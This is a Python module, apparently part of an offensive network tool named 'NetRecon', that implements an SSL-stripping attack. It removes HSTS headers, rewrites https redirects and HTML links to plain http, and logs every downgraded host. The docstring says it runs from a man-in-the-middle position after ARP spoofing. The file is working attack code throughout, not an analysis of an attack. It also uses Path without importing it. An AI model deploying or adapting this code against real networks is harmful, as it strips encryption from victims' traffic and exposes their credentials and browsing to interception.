"""
NetRecon — SSL Stripper
Downgrades HTTPS connections to HTTP by:
- Rewriting Location: https:// → http://
- Stripping Strict-Transport-Security headers
- Rewriting href/src/action in HTML bodies
Requires transparent HTTP proxy position (after ARP MITM).
"""

from __future__ import annotations
import re
from typing import Optional

_HSTS_DOMAINS: set[str] = set()   # populated as we see HSTS headers


def strip_ssl_headers(headers: dict) -> dict:
    """Modify response headers to remove HTTPS enforcement.

    - Removes ``Strict-Transport-Security``
    - Rewrites ``Location: https://`` → ``http://``

    Args:
        headers: Dict of response headers (modified in place).

    Returns:
        Modified headers dict.
    """
    headers.pop("Strict-Transport-Security", None)
    headers.pop("strict-transport-security", None)

    loc = headers.get("Location") or headers.get("location", "")
    if loc.startswith("https://"):
        headers["Location"] = "http://" + loc[8:]

    return headers


def strip_ssl_body(html: str) -> str:
    """Rewrite ``https://`` to ``http://`` in an HTML response body.

    Handles href, src, action, and background attributes.

    Args:
        html: Raw HTML text.

    Returns:
        HTML with all HTTPS links downgraded to HTTP.
    """
    return re.sub(r'(href|src|action|background)=["\']https://', r'\1="http://', html)


def detect_hsts(host: str, headers: dict) -> bool:
    """Check if a host sends HSTS and track it.

    Args:
        host:    Hostname.
        headers: Response headers dict.

    Returns:
        True if the host is HSTS-protected (response contains HSTS header).
    """
    if "Strict-Transport-Security" in headers or "strict-transport-security" in headers:
        _HSTS_DOMAINS.add(host)
        return True
    return False


def is_hsts_protected(host: str) -> bool:
    """Return True if we've previously seen an HSTS header from this host."""
    return host in _HSTS_DOMAINS


def get_hsts_domains() -> list[str]:
    """Return list of all HSTS-protected domains detected this session."""
    return sorted(_HSTS_DOMAINS)


class SSLStripper:
    """Stateful SSL stripping engine with persistent downgrade logging.

    Designed to be called from the HTTPInterceptor response hook.

    Usage::

        stripper = SSLStripper(session_dir="output/sessions/lab01")

        # In response hook:
        modified_headers = stripper.process_headers(host, resp_headers)
        modified_body    = stripper.process_body(resp_body)
        stripper.save()   # persist log
    """

    def __init__(self, session_dir: str = "output/sessions/mitm"):
        self._session_dir   = Path(session_dir)
        self._session_dir.mkdir(parents=True, exist_ok=True)
        self._log_file      = self._session_dir / "ssl_downgraded.json"
        self._stripped_count = 0
        self._log: list[dict] = []

        if self._log_file.exists():
            try:
                import json as _json
                self._log = _json.loads(self._log_file.read_text())
            except Exception:
                pass

    def process_headers(self, host: str, headers: dict) -> dict:
        """Strip HSTS and rewrite Location headers. Log the downgrade event."""
        import time as _time
        was_hsts = detect_hsts(host, headers)
        modified = strip_ssl_headers(dict(headers))
        loc_changed = modified.get("Location") != headers.get("Location")

        if was_hsts or loc_changed:
            self._stripped_count += 1
            entry = {
                "timestamp": _time.strftime("%Y-%m-%d %H:%M:%S"),
                "host":      host,
                "hsts":      was_hsts,
                "location_rewritten": loc_changed,
                "original_location":  headers.get("Location", ""),
                "new_location":       modified.get("Location", ""),
            }
            self._log.append(entry)
            self._persist()
        return modified

    def process_body(self, html: str) -> str:
        """Rewrite https links in HTML body."""
        return strip_ssl_body(html)

    def get_log(self) -> list[dict]:
        """Return all logged downgrade events."""
        return list(self._log)

    def save(self) -> Path:
        """Persist the downgrade log to disk and return the path."""
        self._persist()
        return self._log_file

    def stats(self) -> dict:
        return {
            "stripped":      self._stripped_count,
            "hsts_domains":  get_hsts_domains(),
            "log_entries":   len(self._log),
        }

    def _persist(self) -> None:
        try:
            import json as _json
            self._log_file.write_text(_json.dumps(self._log, indent=2))
        except Exception:
            pass

